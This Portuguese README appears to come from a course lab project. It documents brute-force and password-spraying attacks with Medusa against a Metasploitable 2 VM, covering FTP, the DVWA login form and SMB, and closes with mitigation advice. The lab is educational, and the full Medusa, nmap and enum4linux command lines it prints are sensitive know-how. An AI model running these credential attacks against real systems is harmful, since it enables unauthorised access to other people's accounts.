# Ataques de Força Bruta com Kali Linux e Medusa (Ambiente Controlado)

Projeto prático desenvolvido para o desafio da **DIO**, simulando cenários de ataques de força bruta e *password spraying* contra serviços vulneráveis em ambiente controlado, com foco em compreensão técnica, validação de acessos e medidas de prevenção.

> ⚠️ **Aviso Ético:** Todos os testes foram executados exclusivamente em ambiente de laboratório isolado (máquinas virtuais locais em rede *Host-Only*), com fins estritamente educacionais.

---

## 🖥️ Ambiente de Laboratório

| Função | Sistema | Endereço IP | Rede |
| :--- | :--- | :--- | :--- |
| **Atacante** | Kali Linux | `192.168.56.102` | VirtualBox (Host-Only) |
| **Alvo** | Metasploitable 2 (inclui FTP, DVWA e SMB) | `192.168.56.101` | VirtualBox (Host-Only) |

### Ferramentas Utilizadas
- **Medusa** (ataques de força bruta e *password spraying*)
- **Ping & Nmap** (verificação de conectividade e descoberta de portas/serviços)
- **Enum4linux & Smbclient** (enumeração e validação de acesso SMB)
- **FTP client** (validação de acesso FTP)

---

## 📁 Estrutura do Repositório

```text
.
├── images/        # Capturas de tela dos comandos executados no laboratório
├── wordlists/     # Listas de usuários e senhas criadas para os testes
│   ├── users.txt
│   ├── pass.txt
│   ├── smb_users.txt
│   └── senhas_spray.txt
└── README.md      # Documentação completa do projeto
```

---

## 🔍 1. Reconhecimento Inicial

Antes de iniciar os testes com o Medusa, foi validada a conectividade entre o Kali Linux e o Metasploitable 2 e feito o mapeamento das portas relevantes (`21`, `22`, `80`, `445` e `139`):

```bash
ping -c 4 192.168.56.101
nmap -sV -p 21,22,80,445,139 192.168.56.101
```

![Teste de conectividade com ping](images/01-ping-metasploitable.png)
![Mapeamento de portas com Nmap](images/02-nmap-scan.png)

---

## 🔓 2. Cenário 1: Força Bruta em FTP

### Teste de conexão e criação das wordlists
Primeiro, foi verificada a resposta do serviço FTP e criadas as wordlists simples [`wordlists/users.txt`](wordlists/users.txt) e [`wordlists/pass.txt`](wordlists/pass.txt):

```bash
ftp 192.168.56.101
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

![Teste de conexão FTP](images/03-ftp-teste-conexao.png)
![Criação da wordlist de usuários](images/04-wordlist-users.png)
![Criação da wordlist de senhas](images/05-wordlist-pass.png)

### Execução do ataque com Medusa
```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

![Execução do Medusa no serviço FTP](images/06-medusa-ftp.png)

**Resultado:** O Medusa identificou credenciais válidas no serviço FTP, permitindo validar o acesso à máquina alvo.

---

## 🌐 3. Cenário 2: Automação de Tentativas em Formulário Web (DVWA)

Para o cenário web, foi utilizado o módulo `http` do Medusa apontando para a página de login do **DVWA** (`/dvwa/login.php`), definindo o formato do formulário (`FORM`) e a mensagem de falha (`FAIL=Login failed`) para identificar quando uma tentativa é bem-sucedida:

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6
```

![Execução do Medusa no formulário web do DVWA](images/07-medusa-dvwa-http.png)

**Resultado:** Foi possível obter acesso válido à aplicação web DVWA a partir da wordlist utilizada.

---

## 📂 4. Cenário 3: Enumeração e Password Spraying em SMB

### Enumeração de usuários
Para evitar tentativas cegas, foi utilizado o `enum4linux` para coletar informações sobre usuários e compartilhamentos SMB, salvando a saída para análise:

```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
less enum4_output.txt
```

![Enumeração SMB com enum4linux](images/08-enum4linux-smb.png)
![Análise da saída do enum4linux](images/09-less-enum4-output.png)

### Wordlists e Password Spraying com Medusa
Com base nos usuários identificados, foram criadas as listas [`wordlists/smb_users.txt`](wordlists/smb_users.txt) e [`wordlists/senhas_spray.txt`](wordlists/senhas_spray.txt), e executado o módulo `smbnt`:

```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

![Criação da wordlist de usuários SMB](images/10-wordlist-smb-users.png)
![Criação da wordlist de password spraying](images/11-wordlist-senhas-spray.png)
![Execução do Medusa com módulo smbnt](images/12-medusa-smb-spray.png)

### Validação de acesso
Após encontrar a credencial válida, o acesso aos compartilhamentos SMB foi confirmado com o `smbclient`:

```bash
smbclient -L //192.168.56.101 -U msfadmin
```

![Validação de acesso SMB com smbclient](images/13-smbclient-validacao.png)

---

## 🛡️ 5. Recomendações de Mitigação

> **Reflexão principal:** A segurança começa pelo básico bem feito. Não adianta investir alto em *firewalls* e soluções complexas se credenciais padrão, senhas fracas e serviços expostos continuam sem proteção básica.

Medidas práticas para mitigar os cenários testados:

- **Política de senhas fortes e eliminação de credenciais padrão:** Substituir imediatamente usuários e senhas padrão (como `msfadmin/msfadmin` ou `123456`) por senhas longas, únicas e complexas.
- **Bloqueio de tentativas e *Rate Limiting*:**
  - Em serviços de rede (FTP/SSH/SMB), utilizar ferramentas como **Fail2Ban** ou políticas de bloqueio temporário de conta após falhas consecutivas.
  - Em formulários web (como o DVWA), aplicar limitação de taxa (*rate limiting*), *CAPTCHA* após tentativas inválidas e atraso progressivo (*exponential backoff*).
- **Autenticação Multifator (MFA):** Sempre que possível, habilitar MFA para impedir que apenas a descoberta da senha garanta acesso.
- **Redução da superfície de ataque:**
  - Desativar serviços desnecessários ou legados (substituir FTP sem criptografia por **SFTP** ou **FTPS**).
  - Restringir o acesso administrativo e compartilhamentos SMB apenas a IPs/redes autorizadas e desabilitar enumeração anônima.
- **Monitoramento e Logs:** Centralizar logs de autenticação para detectar picos de falhas de login típicos de força bruta e *password spraying*.
